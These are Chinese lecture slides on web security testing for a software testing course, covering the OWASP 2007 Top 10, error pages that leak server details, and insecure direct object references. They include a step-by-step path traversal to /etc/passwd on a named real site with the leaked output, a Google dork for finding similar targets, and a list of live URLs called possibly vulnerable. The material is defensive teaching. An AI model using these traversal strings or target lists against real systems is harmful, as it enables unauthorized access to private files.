---
source_id: software-testing-035
course_id: software_testing
title: "软件测评-7-Web安全性测试"
original_file: "学科资料/软件测试与质量保证/计院PPT/软件测评-7-Web安全性测试.ppt"
document_role: note
year: 
locator_type: slide
---

# 软件测评-7-Web安全性测试

<!-- slide: 1 -->

- <number>
- 2010年度广州市电子商务发展专项资金
- 扶持项目
- 软件测试与质量保障
- 华南理工大学计算机科学与工程学院
- 聂勇伟 副教授
- nieyongwei@scut.edu.cn
- 第七章 - Web安全性测试

> 备注：Web安全性:病毒网络传播才有意义
安全性测试：必须先要知道安全屏障是怎么被突破的，才能进行有效的测试
安全漏洞是一些已知的，甚至是已经被解决的，而不是最新的。但是原则上差不多

<!-- slide: 2 -->

## 目录

- Web对象直接引用
- 二
- 三
- 四
- 恶意代码执行
- 一
- 背景
- 注入攻击
- 五
- 跨站脚本攻击
- 六
- Google Hack
- OWASP漏洞攻防
- 七

<!-- slide: 3 -->

- Web来源于World Wide Web，Web系统是Internet的重要组成部分，形形色色的Web系统正在改变着我们的生活：
淘宝网（橙色标志）。
当当网（dangdang.com）。
ICBC 中国工商银行。
- 网上购物
- 网上汇款交费
- 写博客
- Web小游戏
一张巴拉克·奥巴马挥手的新闻照片，右下角有 XINHUANET 水印。
- 竞选
- 网上营业厅
- Web丰富了我们的生活
EXPO 2010 SHANGHAI CHINA；中国电信 CHINA TELECOM；中国2010年上海世博会全球合作伙伴 / Global Partner of Expo 2010 Shanghai China；网上营业厅·广东 / Guangdong e-Customer Service Center。

<!-- slide: 4 -->

## 软件安全测试

- 软件安全测试是指有关验证软件的安全等级和识别潜在安全性缺陷的过程。其主要目的是查找软件自身程序设计中存在的安全隐患,并检查应用程序对非法侵入的防范能力,根据安全指标不同测试策略也不同。做好软件安全性测试的必要条件是:一是充分了解软件安全漏洞,二是评估安全风险,三是拥有高效的软件安全测试技术和工具。

<!-- slide: 5 -->

## 安全系统防护体系


- 系统之间数据通信和会话访问不被非法侵犯。

- 网络平台、操作系统、基础通用应用平台(服务/数据库等)的安全。

- 基础设施的物理安全。

- 系统数据的机密性、完整性、访问控制和可恢复性。

- 业务运行逻辑安全/业务资源的访问控制；业务交往的不可抵赖性/业务实体的身份鉴别/业务数据的真实完整性

- 实体安全


## 安全系统防护体系
|序号|安全要素|内容|
|---:|---|---|
|1|实体安全|基础设施的物理安全。|
|2|平台安全|网络平台、操作系统、基础通用应用平台(服务/数据库等)的安全。|
|3|数据安全|系统数据的机密性、完整性、访问控制和可恢复性。|
|4|通信安全|系统之间数据通信和会话访问不被非法侵犯。|
|5|应用安全|业务运行逻辑安全/业务资源的访问控制；业务交往的不可抵赖性/业务实体的身份鉴别/业务数据的真实完整性。|
|6|运行安全|对系统安全性的动态维护和保障，控制由于时间推移和系统运行导致安全性的变化。|
|7|管理安全|对相关人员、技术和操作进行管理，总揽以上各安全要素进行控制。|


- 通信安全

- 应用安全

- 数据安全

- 1

- 平台安全

- 2

- 3

- 4

- 5

- 6

- 7

- 对系统安全性的动态维护和保障，控制由于时间推移和系统运行导致安全性的变化。

- 运行安全

- 对相关人员、技术和操作进行管理，总揽以上各安全要素进行控制。

- 管理安全

<!-- slide: 6 -->

## Web 应用的架构

- 数据层
- 中间层
- 客户端


## Web 应用的架构
客户端（台式计算机、移动设备、笔记本）分别与 Internet 双向通信；Internet ↔ 防火墙 ↔ 中间层（Web 服务器、应用服务器）↔ 数据层（数据库，示意两个数据库）。



- Internet






## Web 应用的架构
客户端（台式计算机、移动设备、笔记本）分别与 Internet 双向通信；Internet ↔ 防火墙 ↔ 中间层（Web 服务器、应用服务器）↔ 数据层（数据库，示意两个数据库）。




- 防火墙
- Web
- 服务器
- 应用
- 服务器
- 数据库

<!-- slide: 7 -->

## 信息安全全景



## 信息安全全景
|区域|保护方式/示意|
|---|---|
|桌面|防病毒保护（台式机、移动设备、笔记本）|
|传输|数据加密、SSL|
|网络|防火墙、IDS/IPS|
|Web应用|四个服务器图标，按上下两组相连，左侧支线联通上下组。|
IDS（入侵诊断系统）；IPS（入侵防御系统）。


防病毒保护
信息安全全景从左到右依次为桌面、传输、网络、Web应用。桌面：防病毒保护，涵盖台式电脑、手持设备、笔记本。

传输：数据加密、SSL。
传输


Web应用

网络：防火墙、IDS/IPS。
网络






Web应用栏：4台服务器排列成2×2，两行分别以水平连线连接，左侧竖线连接两行；网络栏通过横向连线连接Web应用栏。
Web应用栏：4台服务器排列成2×2，两行分别以水平连线连接，左侧竖线连接两行；网络栏通过横向连线连接Web应用栏。
- Web
- 服务器
- 应用
- 服务器
Web应用栏：4台服务器排列成2×2，两行分别以水平连线连接，左侧竖线连接两行；网络栏通过横向连线连接Web应用栏。
Web应用栏：4台服务器排列成2×2，两行分别以水平连线连接，左侧竖线连接两行；网络栏通过横向连线连接Web应用栏。
- IDS(入侵诊断系统)
- IPS(入侵防御系统)

> 备注：防火墙是一种用于监控入站和出站网络流量的网络安全设备，可基于一组定义的安全规则来决定是允许还是阻止特定流量。

25 年多来，防火墙一直是网络安全的第一道防线。 它们在安全、可控的可信任内部网络与不可信任的外部网络（如互联网）之间建立了一道屏障。 

防火墙既可以纯硬件或纯软件，也可以是硬件和软件的组合。

<!-- slide: 8 -->

## Web系统逐渐成为企业安全边界之一

- 防火墙
- 加固OS
- Web服务器
- 应用服务器
- 防火墙
- 数据库
- 历史遗留系统
- Web Services
- 文件目录
- 人力系统
- 计费系统
- 定制的应用程序
Web系统逐渐成为企业安全边界之一：原示意分网络层及应用层；网络层包括防火墙、加固OS、Web服务器、应用服务器，应用层为定制的应用程序，右侧为数据库、历史遗留系统、Web Services、文件目录、人力系统、计费系统。图示应用层攻击跨过网络层防护，表明仅使用防火墙、SSL、IDS等网络层措施无法阻止或检测应用层攻击。
- 应用层攻击
- 仅仅使用网络层的防护手段 (防火墙, SSL, IDS, 加固)
- 无法阻止或检测到应用层攻击
- 网络层
- 应用层
- 应用层作为安全边界的一部分，或许有巨大的漏洞

<!-- slide: 9 -->

## 而Web系统的安全性参差不齐……


- 复杂应用系统代码量大、开发人员多、难免出现疏忽；
- 系统屡次升级、人员频繁变更，导致代码不一致；
- 历史遗留系统、试运行系统等多个Web系统共同运行于同一台服务器上；
- 开发人员未经过安全编码培训；
- 定制开发系统的测试程度不如标准的产品；
- ……
- 客户
- 满意
- 界面友好
- 操作方便
- 处理
- 性能
- 实现
- 所有功能
- 架构合理
- 代码修改方便
- 运行
- 稳定
- 没有bug
- 不同模块
- 低耦合
- 相对安全性而言，开发人员更注重系统功能！
- 开发进度与成本
- 开发者的关注点

<!-- slide: 10 -->

## 定制开发的Web应用 = 企业安全的阿基里斯之踵


- “目前，75% 的攻击发生在应用层”
- Gartner, 2006
- “2006年前9个月内新发现4,375 个漏洞. Web漏洞是其中最普遍的三类之一.”
- Mitre Corp, 09/2006，CVE的维护者
  - “产品的定制开发是应用安全中最薄弱的一环”.
  - Gartner, 09/2005
  - “到2009年, 80%的企业都将成为应用层攻击的受害者”.
  - Gartner, 2007


<!-- slide: 11 -->

## Web攻击场景

- 攻击动机
- 攻击方法
- 攻击工具
- 系统漏洞
Web系统逐渐成为企业安全边界之一：原示意分网络层及应用层；网络层包括防火墙、加固OS、Web服务器、应用服务器，应用层为定制的应用程序，右侧为数据库、历史遗留系统、Web Services、文件目录、人力系统、计费系统。图示应用层攻击跨过网络层防护，表明仅使用防火墙、SSL、IDS等网络层措施无法阻止或检测应用层攻击。
- 防范措施
Web攻击场景：上部为黑客相关因素（攻击动机、攻击方法、攻击工具），下部Web服务器的攻击面为系统漏洞及防范措施；动机关联方法/工具，图中实线表示方法及工具与系统漏洞的关系，虚线表示与防范措施的关系。
- 攻击面（attack surface）
- Web服务器
- 黑客

<!-- slide: 12 -->

## Web攻击动机

- 常见Web攻击动机
- 恶作剧；
- 关闭Web站点，拒绝正常服务；
- 篡改Web网页，损害企业名誉；
- 免费浏览收费内容；
- 盗窃用户隐私信息，例如Email；
- 以用户身份登录执行非法操作，从而获取暴利；
- 以此为跳板攻击企业内网其他系统；
- 网页挂木马，攻击访问网页的特定用户群；
- 仿冒系统发布方，诱骗用户执行危险操作，例如用木马替换正常下载文件，要求用户汇款等；
- ……
截图示例：Microsoft Internet Explorer窗口中中国移动网页（www.chinamobile.com）的黑底红字显示：“恳请移动的话费能便宜点不.......”以及“Hacked by 【935fa12ec828a3f3】”。该页面展示网页篡改的历史示例。
- 常用的挂马exploit
- MS07-017 MS Windows Animated Cursor (.ANI) Remote Exploit
- MS07-019
- MS07-004 VML Remote Code Execution
- MS06-073
- MS06-071 XML Core Services Remote Code Execution
- MS06-068
- MS06-067
- MS06-057 WebViewFolderIcod ActiveX
- MS06-055
- MS06-014 MDAC Remote Code Execution
- MS06-013
- MS06-005
- MS06-004
- MS06-001

<!-- slide: 13 -->

## Web攻击方法

- 常见Web攻击方法
- Google hack
- 网页爬行
- 暴力猜解
- Web漏洞扫描
- 错误信息利用
- 根据服务器版本寻找现有的攻击代码
- 利用服务器配置漏洞
- 文件上传下载
- 构造恶意输入（SQL注入攻击、命令注入攻击、跨站脚本攻击）
- HTTP协议攻击
- 拒绝服务攻击
- 其他攻击点利用（Web Services, Flash, Ajax, ActiveX, JavaApplet）
- 业务逻辑测试
- ……
- 收集系统相关的通用信息
- 将系统所有能访问页面，所有的资源，路径展现出来
- URL、口令、数据库字段、文件名都可以暴力猜解，注意利用工具；
- 利用Web漏洞扫描器，可以尽快发现一些明显的问题
- 错误可能泄露服务器型号版本、数据库型号、路径、代码；
- 搜索Google，CVE, BugTraq等漏洞库是否有相关的漏洞
- 服务器后台管理页面，路径是否可以列表等
- 是否可以上传恶意代码？是否可以任意下载系统文件？
- 检查所有可以输入的地方：URL、参数、Post、Cookie、Referer、 Agent、……系统是否进行了严格的校验？
- HTTP协议是文本协议，可利用回车换行做边界干扰
- 用户输入是否可以影响服务器的执行？
- 需要特殊工具才能利用这些攻击点
- 复杂的业务逻辑中是否隐藏漏洞？

<!-- slide: 14 -->

## Web攻击工具：WebScarab

- 特色：
  - HTTP协议完全可见（可以完全操作所有的攻击点）
  - 支持HTTPS (包括客户端证书)
  - 全程数据与状态记录，可随时回顾

- http://www.owasp.org
- OWASP=Open Web Application Security Project，OWASP是最权威的Web应用安全开源合作组织，其网站上有大量的Web应用安全工具与资料。
- Nokia是其成员之一
- WebScarab是OWASP组织推出的开源工具，可应用于一切基于HTTP协议系统的调试与攻击；


<!-- slide: 15 -->

## Web攻击面：不仅仅是浏览器中可见的内容

- 访问资源名称
- GET与POST参数
- Referer与User Agent
- HTTP 方法
- Cookie
- Ajax
- Web Service
- Flash客户端
- Java Applet
- POST /thepage.jsp?var1=page1.html HTTP/1.1
- Accept: */*
- Referer: http://www.myweb.com/index.html
- Accept-Language: en-us,de;q=0.5
- Accept-Encoding: gzip, deflate
- Content-Type: application/x-www-url-encoded
- Content-Lenght: 59
- User-Agent: Mozilla/4.0
- Host: www.myweb.com
- Connection: Keep-Alive
- Cookie: JSESSIONID=0000dITLGLqhz1dKkPEtpoYqbN2
- uid=fred&password=secret&pagestyle=default.css&action=login
- 直接可在浏览器中利用的输入
- 所有输入点
- 更多输入点
- 黑客实际利用的输入点

<!-- slide: 16 -->

## Web攻击漏洞：安全漏洞库

- Securityfocus网站的漏洞库名称为Bugtraq，它给每个漏洞编号叫Bugtraq ID。它的网址为：http://www.securityfocus.com/bid。
- Cve是和Bugtraq齐名的漏洞库，它给漏洞库编号叫CVE ID，它的网址为：http://cve.mitre.org/。
- CVE与Bugtraq漏洞库都会对确认的漏洞进行统一编号，其编号是业界承认的统一标准，有助于避免混淆。在这些漏洞库中都可以查到大量的Web应用漏洞。

<!-- slide: 17 -->

## 安全防护策略



| 安全防护策略 | 说明 |
|---|---|
| 安全日志 | 记录非法用户的登录名、操作时间、IP地址及内容等。 |
| 入侵检测 | 从系统内部和各种网络资源中主动采集信息，从中分析可能的网络入侵或攻击。 |
| 隔离防护 | 将系统中的安全部分与非安全部分进行隔离的措施，主要是防火墙和协议隔离。 |
| 漏洞扫描 | 对软件系统及网络系统进行与安全相关的检测，找出安全隐患和可被黑客利用的漏洞。 |
| 病毒防治 | 采用集中式管理，分布式杀毒等防毒技术。 |



<!-- slide: 18 -->

## 安全性测试的方法



| 方法 | 说明 |
|---|---|
| 功能测试 | 对涉及到安全的软件功能：用户管理、权限管理、加密系统、认证系统等进行测试。采用黑盒测试方法。 |
| 漏洞扫描 | 使用特定的漏洞扫描软件完成。漏洞扫描软件分为主机漏洞扫描（Host Scanner）和网络漏洞扫描（Network Scanner）。 |
| 安全日志测试 | 测试日志的完整性、正确性。 |
| 模拟攻击试验 | 冒充、重演、消息篡改、服务拒绝、内部攻击、外部攻击、陷阱门、木马等。 |



<!-- slide: 19 -->

## Web攻击漏洞：2007 OWASP Top 10

- 2007年3月， OWASP对最新的Web应用漏洞按类别进行排名，并将前十名的脆弱性类别编制成册。http://www.owasp.org/index.php/OWASP_Top_Ten_Project
- 其中前5名与SANS定期更新的Top20榜中Web应用脆弱性前5名基本一致。
- http://www.sans.org/top20
- 跨站脚本
- 注入
- 恶意代码
- 引用不当
- CSRF

<!-- slide: 20 -->

## 2007 OWASP Top 10：第一名～第四名

| No. | 漏洞名称 | 简介 | 举例 |
|---|---|---|---|
| A1 | 跨站脚本<br>Cross Site Scripting,简称为XSS | 如果Web应用没有对攻击者的输入进行适当的编码和过滤，就转发给其他用户的浏览器时，可能导致XSS漏洞。<br>攻击者可利用XSS在其他用户的浏览器中运行恶意脚本，偷窃用户的会话，或是偷偷模拟用户执行非法的操作； | 发帖子，发消息 |
| A2 | 注入<br>Injection Flaws | 如果Web应用没有对攻击者的输入进行适当的编码和过滤，就用于构造数据库查询或操作系统命令时，可能导致注入漏洞。<br>攻击者可利用注入漏洞诱使Web应用执行未预见的命令（即命令注入攻击）或数据库查询（即SQL注入攻击）。 | 搜索用户 |
| A3 | 恶意代码执行<br>Malicious File Execution | 如果Web应用允许用户上传文件，但对上传文件名未作适当的过滤时，用户可能上载恶意的脚本文件（通常是Web服务器支持的格式，如ASP，PHP等）；<br>脚本文件在Include子文件时，如果Include路径可以被用户输入影响，那么可能造成实际包含的是黑客指定的恶意代码；<br>上述两种情况是造成恶意代码执行的最常见原因。 | 上传附件，上传头像 |
| A4 | 对象直接引用<br>Insecure Direct Object Reference | 访问内部资源时，如果访问的路径（对文件而言是路径，对数据库而言是主键）可被攻击者篡改，而系统未作权限控制与检查的话，可能导致攻击者利用此访问其他未预见的资源； | 下载文件 |

<!-- slide: 21 -->

## 2007 OWASP Top 10：第五名～第十名

| No. | 漏洞名称 | 简介 | 举例 |
|---|---|---|---|
| A5 | 跨站请求伪造<br>Cross Site Request Forgery,简称为CSRF | CSRF攻击即攻击者在用户未察觉的情况下，迫使用户的浏览器发起未预见的请求，其结果往往损害用户本身的利益。<br>CSRF攻击大多利用Web应用的XSS漏洞，也有很多CSRF攻击没有利用XSS而是利用了HTML标签的特性。 | 不明邮件中隐藏的html链接 |
| A6 | 信息泄露与错误处理不当<br>Information Leakage and Improper Error Handling | Web应用可能不经意地泄露其配置、服务器版本、数据库查询语句、部署路径等信息，或是泄露用户的隐私。攻击者可利用这些弱点盗窃敏感信息。 | 错误信息揭示路径 |
| A7 | 认证与会话管理不当<br>Broken Authentication and Session Management | 如果Web应用的认证与会话处理不当，可能被攻击者利用来伪装其他用户身份 |  |
| A8 | 存储不安全<br>Insecure Cryptographic Storge | 如果Web应用没有正确加密存储敏感信息，可能被攻击者盗取。<br>例如攻击者可能通过SQL注入手段获取其他用户的密码，如果Web应用对密码进行了加密，就可以降低此类威胁。 |  |
| A9 | 通讯加密不安全<br>Insecure Communication | 如果Web应用没有对网络通讯中包含的敏感信息进行加密，可能被窃听 |  |
| A10 | URL访问控制不当<br>Failure to Restrict URL Access | 如果Web应用对URL访问控制不当，可能造成用户直接在浏览器中输入URL，访问不该访问的页面 |  |

<!-- slide: 22 -->

## OWASP TOP 10，您打算从哪里开始？


住宅安全类比总览：一幢带阁楼、二楼阳台的独立住宅，左侧相连车库，有车库门、蓝色侧门；正面棕色入户门及卷帘窗；右侧通向露台的玻璃门和侧墙窗、地下室小窗及灰色侧门；庭院有围栏、车、自行车、梯子、池塘与狗窝。
蓝衣人物蹲在蓝色侧门前，检查门锁。
蓝衣人物跪在车库门前，检查门底。
蓝衣人物蹲在棕色入户门旁，检查门锁。
蓝衣人物站在卷帘窗前，透过窗帘观察。
蓝衣人物将梯子置于卷帘窗附近，表示住宅高处也可能存在入口。
蓝衣人物跌倒在露台栏杆旁，面对玻璃门。
蓝衣人物站在梯子上，面对侧墙窗。
蓝衣人物在地下室小格窗旁检查窗户。
蓝衣人物蹲在灰色侧门前，自行车停在旁边。
蓝衣人物蹲在房屋外墙的设备旁，身边有工具箱。
蓝衣人物站在二楼阳台，检查窗户。
- 2
- 3
- 4
- 5
- 6
- 7
- 8
- 9
- 10
- 1

<!-- slide: 23 -->

## 目录

- Web对象直接引用
- 二
- 三
- 四
- 恶意代码执行
- 一
- 背景
- 注入攻击
- 五
- 跨站脚本攻击
- 六
- Google Hack
- OWASP漏洞攻防
- 七

<!-- slide: 24 -->

## 2007 OWASP 第10名：URL访问控制不当

- 举例：有的Web应用对页面权限控制不严，原因是缺乏统一规范的权限控制框架，导致部分页面可以直接从URL中访问，绕开登录认证。
- 防范措施：统一规范权限控制。

| A10 | URL访问控制不当<br>Failure to Restrict URL Access | 如果Web应用对URL访问控制不当，可能造成用户直接在浏览器中输入URL，访问不该访问的页面 |
|---|---|---|

<!-- slide: 25 -->

## 2007 OWASP 第9名

- 举例：网络窃听（Sniffer）可以捕获网络中流过的敏感信息，如密码，Cookie字段等。高级窃听者还可以进行ARP Spoof，中间人攻击。
- 防范措施：通讯加密。

| A9 | 通讯加密不安全<br>Insecure Communication | 如果Web应用没有对网络通讯中包含的敏感信息进行加密，可能被窃听 |
|---|---|---|

- Host A
- Host B
- Router A
- Router B

<!-- slide: 26 -->

## 2007 OWASP 第8名

- 举例：很多Web应用将用户口令以明文的方式保存，一旦黑客能够通过其他漏洞获取这些口令，就可以伪造他人身份登录，包括系统管理员。
- 建议：采用安全的算法加密保存口令。

| A8 | 存储不安全<br>Insecure Cryptographic Storge | 如果Web应用没有正确加密存储敏感信息，可能被攻击者盗取。<br>例如攻击者可能通过SQL注入手段获取其他用户的密码，如果Web应用对密码进行了加密，就可以降低此类威胁。 |
|---|---|---|

<!-- slide: 27 -->

## 2007 OWASP 第7名

- 举例：有的Web应用登录界面允许攻击者暴力猜解口令，在自动工具与字典表的帮助下，可以迅速找到弱密码用户。

| A7 | 认证与会话管理不当<br>Broken Authentication and Session Management | 如果Web应用的认证与会话处理不当，可能被攻击者利用来伪装其他用户身份 |
|---|---|---|

- 防范措施：图片认证码，双因素认证


手机配置网页示例：
- 手机型号：Nokia 6300
- 归属地：China
- 网络：China Mobile
- WAP服务供应商：WAP over GPRS
- MMS服务供应商：MMS over GPRS
- 接入点：Internet over GPRS
- 安全措施：（为了帮助防止自动使用）请输入图像内显示的字符。（附扭曲字符图形验证码示例）
- 手机号码：+8613912345678
- 请用“国际”格式输入电话号码。1. 输入中国的国家代码：+86。2. 去掉开头的零。例如：中国的移动电话号码是：013801234567，就应输入：+8613801234567。
- 按钮：上一步、定制设置数据。



<!-- slide: 28 -->

## 2007 OWASP 第6名

- 举例：错误页面往往泄露系统内部敏感信息
- 防范措施：
- 在所有的运行代码中进行规范的异常处理。
- 已处理的异常和未处理的异常应该始终将提供的可能有助于黑客攻击的信息减到最少。例如在登录系统时，不论是用户名不存在还是密码错误都应该提示相同的错误信息。

| A6 | 信息泄露与错误处理不当<br>Information Leakage and Improper Error Handling | Web应用可能不经意地泄露其配置、服务器版本、数据库查询语句、部署路径等信息，或是泄露用户的隐私。攻击者可利用这些弱点盗窃敏感信息。 |
|---|---|---|

<!-- slide: 29 -->

## 2007 OWASP 第6名：Case 1

- 泄露服务器Tomcat版本


浏览器地址（域名遮挡）：http://[遮挡]/upfiles/cfotrend.jpg

HTTP Status 404 - /upfiles/cfotrend.jpg

- type Status report
- message /upfiles/cfotrend.jpg
- description The requested resource (/upfiles/cfotrend.jpg) is not available.

Apache Tomcat/5.0.30



<!-- slide: 30 -->

## 2007 OWASP 第6名： Case 2

- 泄露数据库查询语句；
- 泄露数据库为Oracle；


地址：`http://[域名遮挡]/download_show.jsp?softwareId=1291'`。网页显示异常，右侧文本截断：
```text
java.sql.SQLException: ORA-01756: quoted string not properly terminated SQL:select
softwareid,sortid,softname,softlanguage,softsize,decode(nvl(softver,''),'','最新',so…
softver,softputdate,softupdate,runset,factoryname,softdescr,downhit,articleid,softid,
softwareid=1291'
```



<!-- slide: 31 -->

## 2007 OWASP 第6名： Case 3

- 泄露数据库为Microsoft SQL Server


Internet Explorer 页面（地址域名遮挡）：`/mainframe.asp?pageid=72'`。
```text
Microsoft OLE DB Provider for SQL Server 错误 '80040e14'
第 1 行: ''' 附近有语法错误。
/mainframe.asp, 行86
```
ETS TOEIC（托业考试）网页导航： 首页、考生报名专区、下载中心、服务模式、授权报名咨询站。



<!-- slide: 32 -->

## 2007 OWASP 第6名： Case 4

- 泄露数据库为MySQL


Internet Explorer 中 Bose 网站截图（地址和站名部分涂黑）。地址末段：`php?tid=3'`。会员登录、购物车、快速搜索；中文 / English。导航：首页、Bose 产品、Bose 科技、Bose 专卖店、服务中心、关于 Bose、最新动态、Bose Club。
错误信息：You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near '3''' at line 1



<!-- slide: 33 -->

## 2007 OWASP 第6名： Case 5

- 泄露服务器目录


SARDS 2 网页（Internet Explorer）：`http://www.indologie.uni-halle.de/Sards2/index.php?page=`。导航 Home、About us、Add、Sponsor、Contact；Menu、Search。
```text
Fatal error: main() [function.require]: Failed opening required '' (include_path='.:') in /www/data/indologie/Sards2/index.php on line 124
```



<!-- slide: 34 -->

## 总结

- 前面简介OWASP漏洞排名第10名到第6名的漏洞攻防；
- 接下来将详细介绍第5名到第1名；
- 我们把XSS与CSRF合并在一起介绍，顺序如下：
- Insecure Direct Object Reference：直接对象引用
- Malicious File Execution：恶意代码
- Injection：注入
- XSS and CSRF：跨站脚本与跨站请求伪造

<!-- slide: 35 -->

## 目录

- Web对象直接引用
- 二
- 三
- 四
- 恶意代码执行
- 一
- 背景
- 注入攻击
- 五
- 跨站脚本攻击
- 六
- Google Hack
- OWASP漏洞攻防
- 七

<!-- slide: 36 -->

## 对象直接引用

| A4 | 对象直接引用<br>Insecure Direct Object Reference | 访问内部资源时，如果访问的路径（对文件而言是路径，对数据库而言是主键）可被攻击者篡改，而系统未作权限控制与检查的话，可能导致攻击者利用此访问其他未预见的资源； | 下载文件 |
|---|---|---|---|

- 目标：获取服务器的etc/passwd文件
- 方法：Web服务器一般缺省不允许攻击者访问Web根目录以外的内容。但是对Web应用却不做限制，因此……
Web系统逐渐成为企业安全边界之一：原示意分网络层及应用层；网络层包括防火墙、加固OS、Web服务器、应用服务器，应用层为定制的应用程序，右侧为数据库、历史遗留系统、Web Services、文件目录、人力系统、计费系统。图示应用层攻击跨过网络层防护，表明仅使用防火墙、SSL、IDS等网络层措施无法阻止或检测应用层攻击。
- 操作系统
- Web应用
- Web服务器
- 我想看etc/passwd
- Access Denied!
- 我想看etc/passwd
- OK!
- 我想看etc/passwd
- OK!

<!-- slide: 37 -->

## 对象直接引用

- Step 1.右键点击中间的图片，查看其链接属性：


phpTrafficA: statistics for www.thaidir.org。浏览器地址：`http://traffic-analysis.elynex.com/index.php?mode=stats&sid=831836&lang=en`。
左栏：Main（Summary、New trends、Daily、Weekly、Monthly）；Who（Operating system、Browser、Country）；Pages（Individual page statistics）；Latest visitors（Details、Path）；Navigation（Path analysis、Entry/exit pages）。
页面图表 Daily visits，横轴 06/07、07/07、08/07、09/07；左轴 Page views（0—500，每100刻度），右轴 Unique visitors（0—60，每10刻度），红色柱为 Page views，蓝色折线为 Unique visitors。红柱大部分低于100，单次峰值约430；蓝线波动约10—40，8月附近最高约48。此图为网页图像属性检查示例，访问量本身不是教学题目数据。



<!-- slide: 38 -->

## 对象直接引用

- Step 2.
- 是否观察到其中file是作为plotStat.php的一个参数传入，那么我们用file指向其他敏感文件试试看：


Properties → General：
- 文件名：plotStat.php?file=tmp.1190116885.txt.php
- Protocol: HyperText Transfer Protocol
- Type: HTML Document
- Address (URL): http://traffic-analysis.elynex.com/plotStat.php?file=tmp.1190116885.txt.php
- Size: 4428 bytes
- Dimensions: 600 × 250 pixels
- Created: 2007-9-18
- Modified: 2007-9-18
- OK、Cancel、Apply（禁用）



<!-- slide: 39 -->

## 对象直接引用

- Step 3. 构造参数/../../../../../../../../../etc/passwd拿到etc/passwd!


Internet Explorer 示例：地址栏呈现 plotStat.php 的 file 参数中重复上级目录片段，末尾为 /etc/passwd；浏览器显示 Unix 账户记录。原截图右侧和底部被裁切，以下为清晰可辨的文本及片段：
```text
root:x:0:0:root:/root:/bin/bash bin:x:1:1:bin:/bin:/sbin/nologin daemon:x…
adm:x:3:4:adm:/var/adm:/sbin/nologin lp:x:4:7:lp:/var/spool/lpd:/sbin/no…
shutdown:x:6:0:shutdown:/sbin:/sbin/shutdown halt:x:7:0:halt:/sbin:/sbin/…
mail:x:8:12:mail:/var/spool/mail:/sbin/nologin news:x:9:13:news:/var/spo…
uucp:x:10:14:uucp:/var/spool/uucp:/sbin/nologin operator:x:11:0:operator:…
games:x:12:100:games:/usr/games:/sbin/nologin gopher:x:13:30:gopher:/var/…
User:/var/ftp:/sbin/nologin nobody:x:99:99:Nobody:/:/sbin/nologin vcsa:x:…
owner:/dev:/sbin/nologin mailnull:x:47:47::/var/spool/mqueue:/dev/null rp…
ntp:x:38:38::/etc/ntp:/sbin/nologin rpc:x:32:32:Portmapper RPC user:/:/sb…
```



<!-- slide: 40 -->

## 对象直接引用

- Step 4. 推广开去：攻击，Google搜索 inurl:"download.jsp?file="：


Google 搜索历史截图：查询词 `inurl:"download.jsp?file="`；网页、图片、资讯、地图、论坛、更多；Google 搜索、高级搜索、使用偏好；所有网页、中文网页、简体中文网页。约有711项符合查询结果。
首条：[PDF] Annual Report 2006
文件格式：PDF/Adobe Acrobat - HTML 版。
Lufthansa Cargo AG. 2006, in thousands of euros. 2005, in thousands of euros. Economic Indicators (IFRS). Sales revenues. 2844928. 2752450. Pre-tax profit. 120660. 117058. Operating profit. 81525. 108176. Staff costs ...
结果地址显示 Lufthansa Cargo 网站的 Jahresbericht_2006_e.pdf。



<!-- slide: 41 -->

## 对象直接引用

- 下面这些链接都可能被攻击……
- http://www.swscreen.co.uk/download.asp?path=/./download.asp
- http://webhelp.swu.ac.th/download.asp?file=download.asp
- http://www.lgmazak.com.cn/LGMazak/Sales/DownLoad/DownLoad.aspx?File=/LGMazak/Sales/DownLoad/DownLoad.aspx
- http://60.28.77.221:8080/haiyou/upload/download.jsp?file=index.jsp

<!-- slide: 42 -->

## 其他资源类型

- 例如某Web应用允许用户查询自己账号的余额信息，其链接如下：
- http://..../history.jsp?userid=?
- 有心的用户可能填写其他用户的id再访问，如果开发者在服务器端没有进行权限控制，判断此id是否能被当前会话的用户访问，就可能泄露其他用户的隐私信息。
- 复杂的系统存在大量的相互引用访问，如果开发者不能有效地进行权限控制，就可能被恶意引用。

<!-- slide: 43 -->

## 真实的故事

- Google-Docs用户可以偷窃所有其他用户的文档！


Google Docs 分享界面：Preview、Print、Email、Share（选中）、Publish。
This document is currently shared.
- Email everyone
- Create event with everyone
- Preview document as a viewer
- View RSS feed of document changes
Collaborators (2) - remove all
Collaborators may edit the document.
- Me - owner
- 另一协作者名称不清晰
- Email collaborators（红框标出）
- Create event with collaborators


- 在google-docs上有个链接可以将您的文档发送给合作者。
- GET /Dialogs/EmailDocument?DocID=<ANY DOC ID HERE> HTTP/1.1
- 然而，google却没有检查参数中的DOCID是否属于您。所以，您可以猜测他人文档的ID并利用这个链接让google把文档邮给您。
- http://xs-sniper.com/blog/2007/09/28/all-your-google-docs-are-belong-to-us/

<!-- slide: 44 -->

## 防范措施

- 此类漏洞没有统一的防范措施。要求编码者有良好的安全意识，在编写资源访问代码时，要仔细考虑资源引用是否可以被黑客篡改。
- Php应用常见的Remote/Local File Inclusion（简称RFI/LFI）漏洞就是因为系统在包含脚本文件时，包含的路径可被黑客篡改。
- 2007年9月26日16:00点在http://www.milw0rm.com/webapps.php的前几个漏洞如下：
- 2007-09-26 FrontAccounting 1.13 Remote File Inclusion Vulnerabilities
- 2007-09-24 sk.log <= 0.5.3 (skin_url) Remote File Inclusion Vulnerability
- 2007-09-24 DFD Cart 1.1 Multiple Remote File Inclusion Vulnerabilities
- 2007-09-23 phpFullAnnu (PFA) 6.0 Remote SQL Injection Vulnerability
- 2007-09-23 helplink 0.1.0 (show.php file) Remote File Inclusion Vulnerability
- 2007-09-23 PHP-Nuke addon Nuke Mobile Entartainment LFI Vulnerability
- 2007-09-23 Wordsmith 1.1b (config.inc.php _path) Remote File Inclusion Vuln
- 2007-09-22 Black Lily 2007 (products.php class) Remote SQL Injection Vulnerability
- 2007-09-22 Clansphere 2007.4 (cat_id) Remote SQL Injection Vulnerability
- 2007-09-21 CMS Made Simple 1.2 Remote Code Execution Vulnerability
- 2007-09-21 iziContents <= RC6 (RFI/LFI) Multiple Remote Vulnerabilities
- 2007-09-21 Joomla Component com_slideshow Remote File Inclusion Vulnerability
- 2007-09-21 neuron news 1.0 (index.php q) Local File Inclusion Vulnerability

<!-- slide: 45 -->

## 目录

- Web对象直接引用
- 二
- 三
- 四
- 恶意代码执行
- 一
- 背景
- 注入攻击
- 五
- 跨站脚本攻击
- 六
- Google Hack
- OWASP漏洞攻防
- 七

<!-- slide: 46 -->

